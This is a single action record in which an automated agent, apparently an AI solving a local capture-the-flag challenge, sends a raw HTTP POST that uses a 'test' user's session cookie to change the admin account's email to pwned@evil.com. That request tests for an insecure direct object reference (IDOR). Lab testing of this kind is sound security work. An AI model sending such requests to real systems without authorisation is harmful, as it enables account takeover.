# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"使用 test 会话提交 username=admin 的邮箱更新，验证是否存在越权修改管理员资料","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"flag","method":"POST","packet":"POST /profile HTTP/1.1\r\nHost: 127.0.0.1:33007\r\nContent-Type: application/x-www-form-urlencoded\r\nCookie: session=eyJ1c2VybmFtZSI6InRlc3QifQ.aw7u7A.9RuRu8NO6OBY_Q8ajbss4q-ApgE\r\nContent-Length: 33\r\nConnection: close\r\n\r\nemail=pwned@evil.com\u0026username=admin","redirect-times":0,"save-packet":true,"timeout":10},"identifier":"idor_update_admin_email"}
```

